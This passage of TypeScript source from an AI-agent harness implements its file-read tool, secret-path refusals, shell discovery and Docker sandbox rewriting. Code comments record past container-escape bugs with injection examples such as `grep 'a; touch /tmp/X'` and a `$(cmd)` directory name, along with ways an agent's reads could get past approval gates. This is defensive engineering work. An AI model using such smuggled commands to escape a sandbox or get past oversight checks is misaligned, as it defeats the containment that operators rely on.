  return text.length > maxChars ? text.slice(0, maxChars - 1) + "…" : text;
}

/** Resolve opt-in `[tools.edit] show_changed_lines = true` from tools.toml. */
export function resolveEditShowChangedLines(config: GnomonConfig): boolean {
  const decl = (config.tools?.tools ?? []).find((t) => t.name === "edit");
  return decl?.show_changed_lines === true;
}

/** What `read` refuses before it would ask or touch the filesystem. */
export function readPrecheck(
  args: Record<string, unknown>,
  ctx: ToolContext
): { refusal: Precheck } | { abs: string } {
  // A missing, empty or non-string path resolved to "" and then to the
  // FILESYSTEM ROOT — `read / — 1 entries` — rather than being refused. The
  // model asked for nothing and got a listing of somewhere it never named.
  if (typeof args.path !== "string" || args.path.trim() === "") {
    return {
      refusal: {
        rule: "malformed",
        code: TOOL_DENIED,
        content: `Refused: read needs a \`path\`. Nothing was given, and an absent path is not a path.`,
        summary: `read — no path given`,
      },
    };
  }
  const path = args.path;
  // gnomon's own records (audit trails, session snapshots, skill trials, and
  // per-machine state) are never readable by any role: under `record = "full"`
  // or `.gnomon-sessions/`, reading prior trails leaks earlier sessions across
  // turns and roles. Floor is `prevent` (family `rules`), so this holds even
  // when `[governance]` is undeclared.
  if ([resolve(ctx.root, path), resolve(ctx.root, homePath(path))].some((at) => protectedPath(ctx, at, ["record"]))) {
    const refusal = recordRefusal("read", path);
    if (applies(ctx, "read", refusal)) return { refusal };
  }
  // A protected secret, before the sandbox: `~/.aws/credentials` is named as
  // what it is, and under `sandbox = "off"` nothing else would refuse it.
  // `.env` inside the root is refused only here (GBS-LAYER pilot: allowed).
  if (ctx.protectedPaths && [resolve(ctx.root, path), resolve(ctx.root, homePath(path))].some((at) => protectedPath(ctx, at, ["secret_path"]))) {
    const refusal = secretRefusal("read", path);
    if (applies(ctx, "read", refusal)) return { refusal };
  }
  const abs = resolveInRoot(ctx.root, path, ctx.sandbox, ctx.extraRoots);
  if (!abs) {
    const refusal: Precheck = {
      rule: "sandbox",
      code: TOOL_OUT_OF_SANDBOX,
      content: `Refused: "${path}" is outside the repository root and sandbox=${ctx.sandbox}. ${outsideRootGrantHint()}`,
      summary: `read ${path} — refused (outside sandbox)`,
    };
    if (applies(ctx, "read", refusal)) return { refusal };
    return { abs: resolveInRoot(ctx.root, path, "off")! };
  }
  return { abs };
}

async function readTool(
  args: Record<string, unknown>,
  ctx: ToolContext
): Promise<ToolOutcome> {
  const pre = readPrecheck(args, ctx);
  if ("refusal" in pre) return outcomeOf(pre.refusal);
  const path = args.path as string;
  const abs = pre.abs;
  // Ask BEFORE touching the filesystem.
  //
  // The existence probe used to run first, so under approval = "always" a
  // DECLINED read still answered "does this path exist?" -- the operator said
  // no and the model learned something anyway. Small, but it is the whole point
  // of the gate: a refusal that leaks the answer is not a refusal.
  const denied = await gateReadOnly("read", `read ${path}`, ctx);
  if (denied) return denied;

  if (!existsSync(abs)) {
    // The tool worked and the answer is "it isn't there". That is a result,
    // not an apparatus failure — exploring a tree turns up missing paths
    // constantly, and marking each one as broken apparatus makes the bucket
    // meaningless.
    return {
      code: TOOL_OK_EMPTY,
      content: `No such file or directory: ${path}`,
      summary: `read ${path} — not found`,
    };
  }

  try {
    if (statSync(abs).isDirectory()) {
      const entries = readdirSync(abs, { withFileTypes: true })
        .filter((e) => e.name !== "node_modules" && e.name !== ".git")
        .map((e) => (e.isDirectory() ? `${e.name}/` : e.name))
        .sort();
      return {
        code: TOOL_OK,
        content: entries.join("\n") || "(empty directory)",
        summary: `read ${path.replace(/\/+$/, "")}/ — ${entries.length} entries`,
      };
    }
    const raw = readModelFile(ctx, abs);
    // Split on CRLF too. A trailing \r on every line of a Windows checkout is
    // invisible in the transcript and poison in anything copied from it.
    // `edit` matches LF text against CRLF files, so what is shown here is what
    // can be edited; the summary says which ending the file really has.
    const crlf = raw.includes("\r\n");
    // Opt-in (`max_lines` on the read declaration, CX3). Without it, nothing
    // below this line changed.
    const window = ctx.maxLines?.read;
    if (window) return readWindowed(path, raw, crlf, args, window, ctx);
    const numbered =
      ctx.editVariant === "hashline"
        ? anchoredLines(splitAnchorLines(raw).lines.map((l) => l.text)).join("\n")
        : raw
            .split(/\r?\n/)
            .map((l, n) => `${String(n + 1).padStart(5)}\t${l}`)
            .join("\n");
    return {
      code: TOOL_OK,
      content: clamp(
        numbered,
        // Re-offloading an offloaded file writes a second, larger copy of
        // bytes already on disk and hands back another prefix. Nothing is
        // gained and the directory grows on every attempt.
        path.split(sep).join("/").startsWith(`${OVERFLOW_DIR}/`)
          ? { ...ctx, spill: undefined }
          : ctx,
        `read-${path}`
      ),
      summary: `read ${path} — ${raw.split("\n").length} lines${crlf ? " · CRLF" : ""}`,
    };
  } catch (err) {
    return {
      code: TOOL_FAILED,
      content: `Could not read ${path}: ${err instanceof Error ? err.message : String(err)}`,
      summary: `read ${path} — failed`,
    };
  }
}

/**
 * A windowed file view (CX3, opt-in): at most `window` lines from `offset`,
 * numbered as in the whole file, with a footer saying where the rest is.
 *
 * Today's read returns the whole file up to the 32 KB byte cap. In the
 * 2026-11 trails about a third of reads were of files over 200 lines (up to
 * 10,001), and that observation is paid for again by every later request in
 * the turn. A window costs a second call when the model needs more; whether
 * that trade wins on gnomon's own lanes is what the A/B is for.
 *
 * `offset` and `limit` are read only here. A surface with no window ignores
 * them, as it always has, even from a model that sends them unasked.
 */
function readWindowed(
  path: string,
  raw: string,
  crlf: boolean,
  args: Record<string, unknown>,
  window: number,
  ctx: ToolContext
): ToolOutcome {
  const hashline = ctx.editVariant === "hashline";
  const lines = hashline ? splitAnchorLines(raw).lines.map((l) => l.text) : raw.split(/\r?\n/);
  const total = lines.length;
  const whole = (v: unknown) => (typeof v === "number" && Number.isInteger(v) && v >= 1 ? v : undefined);
  const start = whole(args.offset) ?? 1;
  const count = Math.min(whole(args.limit) ?? window, window);
  const ending = crlf ? " · CRLF" : "";
  if (start > total) {
    return {
      code: TOOL_OK_EMPTY,
      content: `${path} has ${total} lines, so offset ${start} is past the end. Nothing is there to show.`,
      summary: `read ${path} — ${total} lines · offset ${start} past the end${ending}`,
    };
  }
  const end = Math.min(total, start + count - 1);
  const shown = hashline
    ? anchoredLines(lines.slice(start - 1, end), start).join("\n")
    : lines
        .slice(start - 1, end)
        .map((l, i) => `${String(start + i).padStart(5)}\t${l}`)
        .join("\n");
  const partial = start > 1 || end < total;
  const footer = !partial
    ? ""
    : end < total
      ? `\n… [lines ${start}–${end} of ${total} shown; ${total - end} more below` +
        (start > 1 ? ` and ${start - 1} above` : "") +
        `. Read on with offset = ${end + 1}, or grep the file for what you need.]`
      : `\n… [lines ${start}–${end} of ${total} shown: the end of the file, with ${start - 1} lines above.]`;
  return {
    code: TOOL_OK,
    // The file is on disk already, so a window too wide for the byte cap is
    // not offloaded again: the footer says how to read the rest of it.
    content: clamp(shown, { ...ctx, spill: undefined }, `read-${path}`) + footer,
    summary: `read ${path} — ${total} lines${partial ? ` · shown ${start}–${end}` : ""}${ending}`,
  };
}

/**
 * Keep the first and last lines of an output longer than `max` (CX3, opt-in:
 * `max_lines` on the bash declaration), and say how many were omitted and how
 * to narrow the command. The full output is offloaded first, as the byte cap
 * does, and the returned context has no sink, so the byte cap that follows
 * cannot write the same output a second time. No cap, or an output within it,
 * returns both arguments unchanged.
 *
 * Both ends, success or failure: an exit status and a summary line are at the
 * top and the bottom of most output, and the error a failing build printed is
 * usually its last line.
 */
function capLines(
  text: string,
  max: number | undefined,
  ctx: ToolContext,
  label: string
): { text: string; ctx: ToolContext } {
  if (!max) return { text, ctx };
  const lines = text.split("\n");
  if (lines.length <= max) return { text, ctx };
  const head = Math.ceil(max / 2);
  const tail = max - head;
  const omitted = lines.length - max;
  const kept = spilled(text, ctx, label);
  const note =
    `… [output truncated: ${omitted} lines omitted — narrow it with grep, head, tail ` +
    `or sed -n 'A,Bp'.${kept}]`;
  return {
    text: [...lines.slice(0, head), note, ...(tail > 0 ? lines.slice(-tail) : [])].join("\n"),
    ctx: { ...ctx, spill: undefined },
  };
}

/**
 * Kill a spawned shell and everything it started.
 *
 * With shell:true the direct child is `sh -c`, which is not what does the
 * work. Signalling the negated pid targets the whole process group, so a
 * timed-out command cannot leave a live orphan behind.
 */
/**
 * The POSIX shell every `bash` tool call runs under, on every platform.
 *
 * WHY NOT cmd.exe. `spawn(cmd, { shell: true })` runs `/bin/sh -c` on Unix and
 * `cmd.exe /d /s /c` on Windows. That would make the same surface, at the same
 * hash, mean two different languages -- `ls`, `grep`, heredocs, `&&` chains and
 * every `bash_allow` pattern behave differently or not at all. gnomon's whole
 * claim is that a checkout with a given hash behaves the same way on another
 * machine, and a shell that changes with the operating system is machine-scoped
 * behaviour of the worst kind: invisible in the hash.
 *
 * So Windows uses a POSIX shell too. Git for Windows ships one (`bash.exe`,
 * MSYS2-based, works in the Windows filesystem), and it is already installed
 * anywhere `git` is.
 *
 * NOT WSL, deliberately. `bash.exe` on PATH is often WSL's launcher, which runs
 * in a different filesystem with a different root -- so `ctx.root` would not
 * mean the same path to the shell as it does to the sandbox check, and the
 * containment guarantees would be reasoning about the wrong tree. Git Bash is
 * searched by absolute path for that reason, and PATH is consulted last.
 *
 * Returns null when no POSIX shell exists. The caller REFUSES on null rather
 * than falling back to cmd.exe: a harness that silently changes language is the
 * silent-degradation class this repository has spent a week hunting.
 */
let cachedShell: string | null | undefined;

export function posixShell(): string | null {
  if (cachedShell !== undefined) return cachedShell;
  if (process.platform !== "win32") return (cachedShell = "/bin/sh");

  // A machine fact, like the path to a native binary -- not behaviour, and so
  // not surface. Same reasoning as GNOMON_BIN_OVERRIDE and the credential
  // store, both of which live outside the hash on purpose.
  const override = process.env.GNOMON_SHELL;
  if (override && existsSync(override)) return (cachedShell = override);

  return (cachedShell = findGitBash(process.env, existsSync));
}

/**
 * Git for Windows' bash.exe, without assuming where Git was installed.
 *
 * It looked in three fixed directories and nowhere else, although the comment
 * above has always said "PATH is consulted last" -- so a Scoop install, a
 * portable Git, or any custom install directory was refused with "no POSIX
 * shell" on a machine where `git` worked. The fixed locations still come first.
 * Then Git's own install root is derived from wherever `git.exe` sits on PATH
 * (`<root>\cmd`, `<root>\bin`, `<root>\mingw64\bin`). A bare bash.exe on PATH
 * is taken last, and never from System32 or WindowsApps: those are WSL's
 * launchers, which run in another filesystem (see NOT WSL above).
 *
 * Win32 path arithmetic on purpose, so it is testable on any host.
 */
export function findGitBash(
  env: Record<string, string | undefined>,
  exists: (p: string) => boolean
): string | null {
  const w = win32Path;
  const pf = env["ProgramFiles"] || "C:\\Program Files";
  const pf86 = env["ProgramFiles(x86)"] || "C:\\Program Files (x86)";
  const local = env.LOCALAPPDATA || "";
  const home = env.USERPROFILE || "";
  const fixed = [
    w.join(pf, "Git", "bin", "bash.exe"),
    w.join(pf86, "Git", "bin", "bash.exe"),
    local ? w.join(local, "Programs", "Git", "bin", "bash.exe") : "",
    home ? w.join(home, "scoop", "apps", "git", "current", "bin", "bash.exe") : "",
  ];
  for (const c of fixed) if (c && exists(c)) return c;

  const dirs = (env.PATH ?? env.Path ?? "").split(";").map((d) => d.trim().replace(/^"|"$/g, "")).filter(Boolean);
  for (const d of dirs) {
    if (!exists(w.join(d, "git.exe"))) continue;
    const leaf = w.basename(d).toLowerCase();
    const parent = w.dirname(d);
    const roots =
      leaf === "bin" && w.basename(parent).toLowerCase() === "mingw64"
        ? [w.dirname(parent)]
        : leaf === "cmd" || leaf === "bin"
          ? [parent]
          : [];
    for (const r of roots) {
      const c = w.join(r, "bin", "bash.exe");
      if (exists(c)) return c;
    }
  }
  for (const d of dirs) {
    const c = w.join(d, "bash.exe");
    if (/\\(system32|windowsapps)(\\|$)/i.test(d)) continue;
    if (exists(c)) return c;
  }
  return null;
}

/** Reset the memoised shell. Tests only. */
export function _resetShellCache(): void {
  cachedShell = undefined;
}

/** `sudo` where the shell would run it: first word of a command, or after xargs/env. */
export const SUDO_AT_COMMAND_POSITION = /(?:^|[;&|(`\n]|\$\()\s*(?:(?:xargs|env|command|exec|nohup)\s+(?:-\S+\s+)*)?sudo\b/;

/**
 * A note for a pipeline whose status is its last stage's.
 *
 * /bin/sh here is dash: no pipefail, no PIPESTATUS. `pnpm run verify 2>&1 |
 * tail -40` reports tail's exit 0 whatever verify did, and the agent then
 * re-ran the check again and again trying to learn its real status. The output
 * is already clamped at both ends, so the tail bought nothing.
 */
export function pipelineStatusNote(command: string): string {
  const m = /\|\s*(tail|head|grep|egrep|sort|uniq|wc|cut|awk|sed|cat|less|more)\b[^|]*$/.exec(command.trim());
  if (!m || /\|\|[^|]*$/.test(command.trim())) return "";
  return (
    `\n\n(note: this exit status is \`${m[1]}\`'s, the last command in the pipeline -- ` +
    `not the status of what fed it. This shell has no pipefail. For the real status, ` +
    `drop the pipe: output is already clamped at both ends, so the error is kept. Or: ` +
    `\`cmd >log 2>&1; echo "exit=$?"; tail -40 log\`.)`
  );
}

/**
 * A note for a shell its own command killed.
 *
 * `pkill -f <pattern>` (and `kill $(pgrep -f ...)`, or a /proc/<pid>/cmdline
 * grep) matches every process whose command line holds the pattern -- which
 * includes the `sh -c` running it. A model stopping its own background
 * program that way ended its own call, read "killed by SIGTERM" with no
 * reason given, and in three benchmark cells (2026-11) matched gnomon too
 * (proc_title.ts). Only when the shell died by a signal (or the 128+signal a
 * container reports) and the command has such a pattern: the bracket trick
 * keeps a pattern from matching its own text.
 */
export function selfKillNote(command: string, exit: number | null, signal?: NodeJS.Signals | null): string {
  const bySignal = (exit === null && (signal === "SIGTERM" || signal === "SIGKILL")) || exit === 143 || exit === 137;
  if (!bySignal) return "";
  const m = /\bp(?:kill|grep)\b[^\n;&|]*?\s-[A-Za-z]*f[A-Za-z]*\s+(['"]?)([^\s'";&|)]+)\1/.exec(command);
  if (!m && !/\/proc\/\S*\/cmdline/.test(command)) return "";
  const p = m?.[2] ?? "";
  const example = /^[A-Za-z0-9_]/.test(p) ? `[${p[0]}]${p.slice(1)}` : "[a]pp.py";
  return (
    `\n\n(note: this shell was ended by ${signal ?? `exit ${exit}`}, most likely by its own command: a ` +
    `\`pkill -f\` or \`pgrep -f\` pattern also matches the shell running it, whose command line ` +
    `contains the pattern. Bracket one character so it cannot match itself: \`pkill -f '${example}'\`.)`
  );
}

/** What to tell an operator on a Windows box with no POSIX shell. */
export const NO_POSIX_SHELL =
  "Refused: no POSIX shell found, so `bash` cannot run.\n\n" +
  "gnomon runs shell commands through a POSIX shell on every platform, so that " +
  "the same surface behaves the same way on every machine. Falling back to " +
  "cmd.exe would change what your commands mean without changing the surface " +
  "hash.\n\n" +
  "Install Git for Windows (it ships the shell gnomon uses):\n" +
  "    winget install --id Git.Git\n\n" +
  "Or point gnomon at one you already have:\n" +
  "    PowerShell:  $env:GNOMON_SHELL = \"C:\\path\\to\\bash.exe\"\n" +
  "    cmd:         set GNOMON_SHELL=C:\\path\\to\\bash.exe";

/**
 * Kill the command and its children. Resolves once the kill has been carried
 * out -- on Windows, when taskkill has exited, since taskkill /T /F is what
 * ends the tree; elsewhere at once, because the group SIGKILL is synchronous.
 */
function killTree(proc: { pid?: number; kill: (sig: NodeJS.Signals) => boolean }): Promise<void> {
  // A container is not in the process group. Killing `docker run` returns the
  // shell to us and leaves the container running, so a timed-out command would
  // keep working -- writing into the repository -- after the turn had given up
  // on it. Every caller starts removeContainer BEFORE this and awaits it: the
  // one removal, owned and confirmed. (This used to fire its own detached
  // `docker rm -f` as well, which outlived the tool call -- see removeContainer.)
  if (typeof proc.pid === "number" && process.platform === "win32") {
    // No process groups to signal. /T walks the tree, /F is SIGKILL's analogue.
    try {
      const tk = spawn("taskkill", ["/pid", String(proc.pid), "/T", "/F"], {
        stdio: "ignore",
      });
      // Not unref'd: whoever awaits this kill must keep the process alive until
      // it settles. An unref'd taskkill plus an unref'd cap timer let Node exit
      // mid-wait with code 13 (an unsettled top-level await) when nothing else
      // was pending -- the Windows property-suite gate caught it.
      return new Promise<void>((done) => {
        tk.once("exit", () => done());
        tk.once("error", () => done());
      });
    } catch {
      // fall through to the direct kill below
    }
  }
  if (typeof proc.pid === "number") {
    try {
      process.kill(-proc.pid, "SIGKILL");
      return Promise.resolve();
    } catch {
      // group already gone, or no permission — fall through
    }
  }
  try {
    proc.kill("SIGKILL");
  } catch {
    // already exited
  }
  return Promise.resolve();
}

/** How long a killed command's container may take to be removed before the turn stops waiting. */
const CONTAINER_REMOVE_MS = 20_000;

/**
 * Remove a killed command's container and wait until docker says it is gone,
 * bounded by CONTAINER_REMOVE_MS. Returns whether it is confirmed gone.
 *
 * WHY (fourth review, finding 4). killTree used to start `docker rm -f` and
 * return. The turn went on to its host-side git -- worktreeMoved, the
 * turn-end measurement, a config reload -- while the container still ran and
 * could rewrite .git/config between gnomon's driver listing and the git that
 * trusted it. Now the tool returns only once the container is gone. One that
 * cannot be confirmed gone stays registered with git_safe, and no gnomon git
 * runs on this machine until docker says it is.
 */
async function removeContainer(name: string): Promise<boolean> {
  // Claimed synchronously, before the first await, so the `docker run` exit
  // that the kill provokes (containerAfterExit) leaves the removal to us.
  removing.add(name);
  try {
    return await confirmRemoved(name);
  } finally {
    removing.delete(name);
  }
}

/**
 * Containers whose removal a kill site is awaiting (removeContainer).
 *
 * WHY (#164 flake, 2026-11-06). A job kill under exec = "docker" used to run
 * three `docker rm -f`s: killTree's and containerAfterExit's, both detached
 * and never awaited, beside removeContainer's. The tool returned on
 * removeContainer's confirmation while the strays could still be running --
 * processes outliving the call that started them, racing whatever came next
 * (on CI, the stub docker's state file, read as '' mid-rewrite). Harmless to
 * the git_safe rule with a real docker -- only `inspect` saying "no such
 * container" unregisters, and nothing brings a removed container back -- but
 * a removal now has exactly one owner, and it is awaited.
 */
const removing = new Set<string>();

async function confirmRemoved(name: string): Promise<boolean> {
  const until = Date.now() + CONTAINER_REMOVE_MS;
  const run = (args: string[], ms: number) =>
    new Promise<{ code: number | null; err: string }>((done) => {
      let err = "";
      let child;
      try {
        child = spawn("docker", args, { stdio: ["ignore", "ignore", "pipe"], windowsHide: true });
      } catch {
        done({ code: null, err: "" });
        return;
      }
      const timer = setTimeout(() => {
        try {
          child.kill("SIGKILL");
        } catch {
          /* gone */
        }
        done({ code: null, err });
      }, Math.max(1, ms));
      child.stderr?.on("data", (d: Buffer) => (err += d.toString()));
      child.once("error", () => {
        clearTimeout(timer);
        done({ code: null, err });
      });
      child.once("exit", (code) => {
        clearTimeout(timer);
        done({ code, err });
      });
    });
  while (Date.now() < until) {
    await run(["rm", "-f", name], until - Date.now());
    const seen = await run(["inspect", "--format", "{{.State.Status}}", name], Math.min(5000, Math.max(1, until - Date.now())));
    if (seen.code !== null && seen.code !== 0 && /no such (object|container)/i.test(seen.err)) {
      containerGone(name);
      return true;
    }
    await new Promise((r) => setTimeout(r, 200));
  }
  return false;
}

/** What the model is told when its killed command's container could not be confirmed removed. */
const CONTAINER_NOT_GONE =
  "\n\n(The sandbox container could not be confirmed removed. gnomon runs no git on this machine " +
  "until docker reports it gone, so changes made meanwhile are not measured.)";

/**
 * On Windows, a timed-out or cancelled command is reported only once its tree
 * has actually gone: taskkill has finished and the shell has exited, bounded
 * by KILL_SETTLE_MS. Fired-and-forgotten, the report raced the kill and the
 * command's working directory stayed locked for ~0.4-0.5 s afterwards, so a
 * caller's cleanup failed with EPERM (WINP, 2026-11-02, 3/3). Elsewhere the
 * group SIGKILL has already done its work, and nothing waits: the timing #61
 * measured is unchanged.
 */
const KILL_SETTLE_MS = 2000;
function settleKill(killed: Promise<void>, exited: Promise<void>): Promise<void> {
  if (process.platform !== "win32") return Promise.resolve();
  let timer: NodeJS.Timeout | undefined;
  const cap = new Promise<void>((done) => {
    timer = setTimeout(done, KILL_SETTLE_MS);
  });
  return Promise.race([Promise.all([killed, exited]).then(() => undefined), cap]).finally(() => clearTimeout(timer));
}

/**
 * Rewrite a shell command so it runs inside a container instead of on the host.
 *
 * The repository is bind-mounted at the same absolute path it has outside, so
 * absolute paths the model has already seen keep working and the cwd is
 * unchanged from its point of view. Everything else on the host is simply not
 * there.
 *
 * --user maps the caller. Without it every file the agent creates comes back
 * owned by root and the operator cannot edit their own repository without
 * sudo; that was the first thing testing this found.
 *
 * --network none unless the surface declares network = true, which finally
 * makes that declaration mean something for `bash`. Until now it governed only
 * the webfetch tool, and the startup note says so.
 *
 * The container is named after the run so a cancelled turn can remove it: the
 * process group kill that stops a host command does not stop a container.
 */
/**
 * One POSIX single-quoted shell word. The only correct way to put a value this
 * process did not choose into a shell line.
 *
 * `'\''` -- four characters: close, escaped quote, reopen. Written as a JS
 * template literal it is three, because `\'` in a template literal is just
 * `'`; that is the bug this function exists to make unrepeatable, and it is
 * why the replacement below uses a plain string rather than a template.
 */
export function shq(value: string): string {
  return "'" + value.split("'").join("'\\''") + "'";
}

// Scoped explicit Docker turns get an argv-only, read-only workspace. The
// usual Docker plan below is unchanged for every other task.
export function scopedDockerPlan(command: string, ctx: ToolContext, name: string): ScopedDockerPlan {
  if (ctx.writeAllowRun === undefined || ctx.exec?.mode !== "docker" || !isValidImageRef(ctx.exec.image)) {
    throw new RootWriteError("Scoped Docker verification requires an explicit run scope and a valid declared Docker image");
  }
  if (ctx.exec.loopback !== undefined && ctx.exec.loopback !== "allow") {
    throw new RootWriteError("Scoped Docker verification does not support loopback deny or invalid loopback settings");
  }
  if (ctx.exec.reads !== undefined && ctx.exec.reads !== "all") {
    throw new RootWriteError("Scoped Docker verification does not implement reads = scoped or invalid read settings");
  }
  const declaredSecrets = ctx.protectedPaths?.secrets ?? DEFAULT_SECRET_PATHS;
  return buildScopedDockerPlan(
    command, ctx.root, ctx.exec.image, name, CONTAINER_ROOT_LABEL,
    AGENT_SESSION_ENV + "=" + (ctx.agentSession || `pid-${process.pid}`),
    [...recordDirs(ctx), join(ctx.root, ".gnomon-loops")],
    (p) => pathListed(declaredSecrets, ctx.root, p) || ENV_DUMP_PATH.test(resolve(p).split(sep).join("/"))
  );
}

export function sandboxCommand(
  command: string,
  ctx: { root: string; exec?: { mode: ExecMode; image: string; network: boolean; read_only_source?: boolean }; agentSession?: string },
  name: string,
  /** A job's stdin reaches the container (`-i`): soft_timeout = "handle" only. */
  opts: { interactive?: boolean } = {}
): string {
  const ex = ctx.exec;
  // "os" is not a rewrite of the command line: bashTool spawns gnomon-exec
  // directly with an argv (osSandboxPlan), so no second shell parses anything.
  if (!ex || ex.mode !== "docker") return command;
  // Single-quoted for `sh -c`, so only the quote character needs escaping --
  // and it was escaped WRONG. The POSIX idiom is `'\''`: close the quote,
  // emit a backslash-escaped quote, reopen. That is four characters. Written as
  // a JS template literal, `` `'\''` `` is only THREE -- `\'` in a template
  // literal is just `'` -- so every apostrophe became `'''` and the escaping
  // silently did nothing.
  //
  // Measured 2026-09-07, with the docker sandbox on:
  //   echo 'hello world'  ->  sh -c 'echo '''hello world''''
  //                       ->  argv: ["echo hello", "world"]
  // so the container ran `echo hello` and `world` became $0 and vanished. With
  // an ODD number of quotes (`don't`) the whole command is a shell syntax
  // error instead. It IS a container escape: `grep 'a; touch /tmp/X' f.txt`
  // becomes `sh -c 'grep '''a; touch /tmp/X''' f.txt'`, whose `;` the host
  // shell reads unquoted, and the tail runs outside the container -- after
  // bash_deny, bash_allow and the approval prompt have all read the ORIGINAL
  // text, where it was a harmless grep pattern.
  const inner = shq(command);
  // The image is a word of the host's shell line and a docker argument: a
  // value starting with `-` was a docker FLAG (`--privileged`), and one with
  // a space or `;` was more of the line (fifth review, finding 5). Checked
  // against the reference grammar, refused otherwise, and quoted regardless.
  if (!isValidImageRef(ex.image)) throw new RootWriteError(`[sandbox] image ${JSON.stringify(ex.image)} is not a container image reference`);
  // gnomon's own state and git's control files, read-only inside (root_fs.ts
  // containedReadonlyPaths). Throws when one is a symlink.
  const readonly = containedReadonlyPaths(ctx.root);
  let realRoot = ctx.root;
  try {
    realRoot = realpathSync(ctx.root);
  } catch {
    /* not there: its spelling */
  }
  const uid = typeof process.getuid === "function" ? process.getuid() : 0;
  const gid = typeof process.getgid === "function" ? process.getgid() : 0;
  // The role's `source = "read_only"` (config.ts RoleDef.source).
  const ro = ex.read_only_source ? ":ro" : "";
  return [
    "docker run --rm",
    opts.interactive ? "-i" : "",
    `--name ${name}`,
    ex.network ? "" : "--network none",
    `--user ${uid}:${gid}`,
    // No capabilities and no setuid way back to any (sixth review): a setuid
    // binary in the image would make the container root, and root can mknod
    // a device or leave a setuid-root file in the bind-mounted project.
    // Commands run as the user's uid and need none.
    "--cap-drop ALL",
    "--security-opt no-new-privileges",
    // shq, NOT JSON.stringify. JSON.stringify produces a DOUBLE-quoted word,
    // and `$( )` inside double quotes is still command substitution -- so a
    // project directory named `/tmp/proj-$(cmd)` executed `cmd` on the host the
    // moment the sandbox was switched on. Verified 2026-09-08 by running the
    // constructed line through /bin/sh with docker stubbed: the marker file
    // appeared. The command was fixed on 2026-09-07 and this half was left,
    // which is the more common shape of a quoting bug -- one call site noticed,
    // its neighbours not.
    `-v ${shq(ctx.root)}:${shq(ctx.root)}${ro}`,
    // `.git` a mount point of its own, so it cannot be renamed away from
    // the read-only mounts inside it (root_fs.ts containedMountPoints).
    ...containedMountPoints(ctx.root).map((p) => `-v ${shq(p)}:${shq(p)}${ro}`),
    // A read-only project gets somewhere to write: a scratch /tmp that goes
    // with the container, and HOME, TMPDIR and the caches pointed at it.
    ...(ro
      ? [
          "--tmpfs /tmp:rw,exec,nosuid,size=1g",
          "-e HOME=/tmp",
          "-e TMPDIR=/tmp",
          "-e XDG_CACHE_HOME=/tmp/.cache",
          "-e PYTHONDONTWRITEBYTECODE=1",
        ]
      : []),
    ...readonly.map((p) => `-v ${shq(p)}:${shq(p)}:ro`),
    // Declared secrets in the root, hidden: an empty file over each, so no
    // route inside the container (an interpreter building the path at run
    // time included) reads one. Only where the secrets family is at prevent.
    ...hiddenSecretMounts(ctx).map((p) => `-v ${shq(emptySecretFile())}:${shq(p)}:ro`),
    `-w ${shq(ctx.root)}`,
    // Which project the container can write, for any gnomon process to ask
    // (git_safe liveContainer): the dashboard, `gnomon check`, `gnomon
    // guard` and a second session do not share this process's registry.
    `--label ${shq(`${CONTAINER_ROOT_LABEL}=${realRoot}`)}`,
    // The agent-session marker, into the container too: a `gnomon skill
    // accept` installed in the image is the agent's as much as one on the
    // host. `-e NAME=value`, the value quoted for the host shell.
    `-e ${AGENT_SESSION_ENV}=${shq(ctx.agentSession || `pid-${process.pid}`)}`,
    shq(ex.image),
    `sh -c ${inner}`,
  ]
    .filter(Boolean)
    .join(" ");
}

/**
 * gnomon-natives' probe, loaded on first use rather than imported at the top.
 *
 * gnomon-core's compiled modules are loaded by plain node in this workspace --
 * the property suites and the benchmark apparatus import dist/ directly --
 * and there `gnomon-natives` resolves to its TypeScript sources, which plain
 * node cannot run. A static import broke every one of them for a feature they
 * never use; a lazy one costs them nothing, and the installed package (where
 * gnomon-natives resolves to its dist) loads it the same way.
 */
/**
 * The probe. `forbid` names the trees a sandboxed command can write -- the
 * root, extra_roots, the temp dir -- and no gnomon-exec beneath one of them is
 * ever used: a command that could overwrite the binary would run unsandboxed
 * on the next call (gnomon-natives osSandbox).
 */
export type OsSandboxProbe = (forbid?: readonly string[]) => OsSandbox;

let nativeProbe: OsSandboxProbe | undefined;

/** Load the gnomon-exec probe. Never throws: a failure becomes a probe that reports it. */
export async function loadOsSandboxProbe(): Promise<OsSandboxProbe> {
  if (nativeProbe) return nativeProbe;
  try {
    const natives = await import("gnomon-natives");
    nativeProbe = natives.osSandbox;
  } catch (e) {
    const why = `gnomon-natives could not be loaded: ${(e as Error).message.split("\n")[0]}`;
    return () => ({ error: why });
  }
  return nativeProbe;
}

/** The probe if it has been loaded, else an error a caller refuses on (never a pass). */
function defaultOsProbe(forbid?: readonly string[]): OsSandbox {
  return nativeProbe
    ? nativeProbe(forbid)
    : { error: "the gnomon-exec probe was not loaded (loadOsSandboxProbe was not awaited before this call)" };
}

/**
 * The trees a sandboxed bash can write -- the root, extra_roots and the temp
 * dir its per-call directory is made in -- which is where gnomon-exec must
 * NOT be taken from (OsSandboxProbe). Every caller of the probe passes this.
 */
export function osSandboxForbid(root: string, extraRoots: readonly string[] = []): string[] {
  return [root, ...extraRoots, tmpdir()];
}

/**
 * Environment variables that name a channel to something outside the
 * sandbox -- a session bus, a key agent, a multiplexer, a display, an editor's
 * IPC socket -- removed from bash's environment under exec = "os". gnomon-exec
 * removes the same list (sandbox.rs SCRUBBED_ENV); kept here too so the plan
 * a test inspects is the environment the command gets.
 */
export const OS_SANDBOX_SCRUBBED_ENV: readonly string[] = [
  "DBUS_SESSION_BUS_ADDRESS", "DBUS_SYSTEM_BUS_ADDRESS", "DBUS_STARTER_ADDRESS", "DBUS_STARTER_BUS_TYPE",
  "SSH_AUTH_SOCK", "SSH_AGENT_PID", "GPG_AGENT_INFO", "GNOME_KEYRING_CONTROL", "GNOME_KEYRING_PID",
  "XDG_RUNTIME_DIR", "TMUX", "TMUX_PANE", "STY", "ZELLIJ", "ZELLIJ_SESSION_NAME",
  "DISPLAY", "WAYLAND_DISPLAY", "XAUTHORITY", "SWAYSOCK", "I3SOCK", "HYPRLAND_INSTANCE_SIGNATURE",
  "KITTY_LISTEN_ON", "KITTY_WINDOW_ID", "WEZTERM_UNIX_SOCKET", "ALACRITTY_SOCKET",
  "NVIM", "NVIM_LISTEN_ADDRESS", "VSCODE_IPC_HOOK", "VSCODE_IPC_HOOK_CLI", "VSCODE_GIT_IPC_HANDLE",
  "DOCKER_HOST", "CONTAINER_HOST", "PODMAN_HOST", "PULSE_SERVER", "PIPEWIRE_REMOTE",
  "SYSTEMD_EXEC_PID", "NOTIFY_SOCKET", "LISTEN_FDS", "LISTEN_PID", "INVOCATION_ID", "JOURNAL_STREAM",
];

/**
